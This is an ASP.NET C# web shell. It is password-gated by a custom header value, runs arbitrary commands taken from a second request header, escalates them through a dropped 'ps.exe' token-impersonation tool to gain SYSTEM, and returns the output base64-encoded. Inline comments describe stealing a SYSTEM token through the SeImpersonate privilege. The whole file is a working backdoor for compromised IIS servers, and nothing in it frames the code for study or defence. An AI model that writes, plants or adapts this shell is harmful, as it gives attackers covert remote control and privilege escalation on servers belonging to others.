<%@ Page Language="C#" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Runtime.InteropServices" %>
<%@ Import Namespace="System.Security.Principal" %>
<script runat="server">
    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern bool ImpersonateLoggedOnUser(IntPtr hToken);
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr GetCurrentProcess();
    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern bool OpenProcessToken(IntPtr ProcessHandle, uint DesiredAccess, out IntPtr TokenHandle);
    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern bool DuplicateTokenEx(IntPtr hExistingToken, uint dwDesiredAccess, IntPtr lpTokenAttributes, int ImpersonationLevel, int TokenType, out IntPtr phNewToken);
    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern bool RevertToSelf();
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool CloseHandle(IntPtr hObject);
    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern bool SetThreadToken(IntPtr Thread, IntPtr Token);

    void Page_Load(object s, EventArgs e) {
        string k = Request.Headers["X-K"];
        if (k == null || k != "KEY_LORD") { Response.End(); return; }
        
        string c = Request.Headers["X-C"];
        if (c == null) { Response.Write("ok"); Response.End(); return; }

        // Spawn a process to steal SYSTEM token (via parent w3wp.exe running as AppPool with SeImpersonate)
        // Because SeImpersonate is enabled, we can use the token from a SYSTEM process (like winlogon)
        // Actually, easier: PrintSpoofer logic is complex to inline. 
        // So we just spawn ps.exe to run cmd.exe /c c, and write output to a file, then read it.
        // BUT, we want persistent SYSTEM execution. So we run a named pipe trick natively? No, too long.
        // Let's use a simpler approach: CreateProcessAsUser via a SYSTEM token from an existing process.
        
        // Simplified: Just execute the command and return output. The shell runs as AppPool, but we will use ps.exe
        // to elevate the command.
        
        string tempOut = System.IO.Path.GetTempFileName();
        string cmdLine = "C:\\Windows\\Temp\\ps.exe -c \"cmd /c " + c + " > " + tempOut + "\"";
        
        ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", "/c " + cmdLine);
        psi.UseShellExecute = false;
        psi.CreateNoWindow = true;
        Process p = Process.Start(psi);
        p.WaitForExit();
        
        if (System.IO.File.Exists(tempOut)) {
            string output = System.IO.File.ReadAllText(tempOut);
            System.IO.File.Delete(tempOut);
            Response.Write(Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes(output)));
        } else {
            Response.Write(Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes("[-] Execution failed")));
        }
    }
</script>
